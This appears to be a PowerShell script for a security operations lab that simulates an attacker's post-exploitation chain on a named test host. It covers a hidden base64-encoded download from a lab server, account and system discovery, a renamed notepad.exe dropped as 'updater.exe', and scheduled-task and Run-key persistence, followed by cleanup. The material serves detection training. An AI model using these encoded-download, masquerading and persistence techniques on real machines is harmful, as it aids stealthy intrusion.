<#
.SYNOPSIS
  INV-02: benign simulation of a post-exploitation chain on SOC-WIN (encoded PowerShell download,
  discovery, masquerading drop, scheduled-task and Run-key persistence) plus a Cleanup stage.

.DESCRIPTION
  Nothing malicious executes. The "payload" is a text file served by SOC-SIEM, and the "implant" is a renamed
  copy of notepad.exe. Each stage prints a UTC timestamp for your timeline.

  Stages: Download, Discovery, Drop, Task, RunKey, All, Cleanup
  Run in an ADMINISTRATOR PowerShell on SOC-WIN only. Do NOT log off between "All" and "Cleanup"
  (the logon task would start the renamed Notepad).

.EXAMPLE
  .\Simulate-EndpointActivity.ps1 -StagingServer 192.168.56.10:8080 -Stage All
  .\Simulate-EndpointActivity.ps1 -Stage Cleanup
#>
[CmdletBinding()]
param(
  [string]$StagingServer = '192.168.56.10:8080',
  [Parameter(Mandatory)][ValidateSet('Download','Discovery','Drop','Task','RunKey','All','Cleanup')][string]$Stage
)

$ErrorActionPreference = 'Stop'
if ($env:COMPUTERNAME -ne 'SOC-WIN') { throw "Runs only on SOC-WIN (current: $env:COMPUTERNAME)." }
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) { throw "Run from an Administrator PowerShell." }

$Drop     = 'C:\Users\Public\updater.exe'
$TaskName = 'OneDriveUpdateCheck'
$RunPath  = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
$RunName  = 'WindowsUpdater'
function Stamp([string]$msg) { Write-Host ("[{0}] {1}" -f (Get-Date).ToUniversalTime().ToString('o'), $msg) }

function Invoke-Download {
  Stamp "STAGE Download: cmd.exe -> powershell -Enc (downloads http://$StagingServer/update.txt)"
  $script = "Invoke-WebRequest -Uri 'http://$StagingServer/update.txt' -OutFile `"`$env:TEMP\update.txt`" -UseBasicParsing"
  $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($script))
  Stamp "Encoded command (UTF-16LE base64): $b64"
  Start-Process -FilePath cmd.exe -ArgumentList "/c powershell.exe -NoP -W Hidden -Enc $b64" -Wait -WindowStyle Hidden
  if (Test-Path "$env:TEMP\update.txt") { Stamp "Downloaded: $env:TEMP\update.txt" } else { Write-Warning "Download failed: is the http.server running and port 8080 allowed in ufw?" }
}

function Invoke-Discovery {
  Stamp "STAGE Discovery: whoami / net user / net localgroup / ipconfig / systeminfo"
  foreach ($c in @('whoami /all', 'net user', 'net localgroup administrators', 'ipconfig /all', 'systeminfo')) {
    $parts = $c.Split(' ', 2)
    $sp = @{ FilePath = $parts[0]; Wait = $true; WindowStyle = 'Hidden'; RedirectStandardOutput = "$env:TEMP\disc-$($parts[0]).txt" }
    if ($parts.Count -gt 1) { $sp.ArgumentList = $parts[1] }
    Start-Process @sp
    Start-Sleep -Milliseconds 800
  }
  Remove-Item "$env:TEMP\disc-*.txt" -ErrorAction SilentlyContinue
}

function Invoke-Drop {
  Stamp "STAGE Drop: copy notepad.exe -> $Drop (masquerading, T1036.005)"
  Copy-Item "$env:WINDIR\System32\notepad.exe" $Drop -Force
}

function Invoke-Task {
  Stamp "STAGE Task: schtasks /create /tn $TaskName -> $Drop at logon (T1053.005)"
  Start-Process -FilePath schtasks.exe -ArgumentList "/create /tn $TaskName /tr $Drop /sc onlogon /rl highest /f" -Wait -WindowStyle Hidden
}

function Invoke-RunKey {
  Stamp "STAGE RunKey: $RunPath\$RunName -> $Drop (T1547.001)"
  Set-ItemProperty -Path $RunPath -Name $RunName -Value $Drop
}

function Invoke-Cleanup {
  Stamp "STAGE Cleanup"
  Start-Process -FilePath schtasks.exe -ArgumentList "/delete /tn $TaskName /f" -Wait -WindowStyle Hidden -ErrorAction SilentlyContinue
  Remove-ItemProperty -Path $RunPath -Name $RunName -ErrorAction SilentlyContinue
  Get-Process -Name updater -ErrorAction SilentlyContinue | Stop-Process -Force
  Remove-Item $Drop, "$env:TEMP\update.txt" -Force -ErrorAction SilentlyContinue
  Stamp ("Task present: {0} | Run value present: {1} | Drop present: {2}" -f `
    [bool](Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue),
    [bool]((Get-ItemProperty $RunPath -ErrorAction SilentlyContinue).$RunName),
    (Test-Path $Drop))
}

switch ($Stage) {
  'Download'  { Invoke-Download }
  'Discovery' { Invoke-Discovery }
  'Drop'      { Invoke-Drop }
  'Task'      { Invoke-Task }
  'RunKey'    { Invoke-RunKey }
  'All'       { Invoke-Download; Start-Sleep 3; Invoke-Discovery; Start-Sleep 3; Invoke-Drop; Start-Sleep 3; Invoke-Task; Start-Sleep 3; Invoke-RunKey
                Stamp "ALL STAGES DONE. Investigate now; run -Stage Cleanup afterwards and before logging off." }
  'Cleanup'   { Invoke-Cleanup }
}
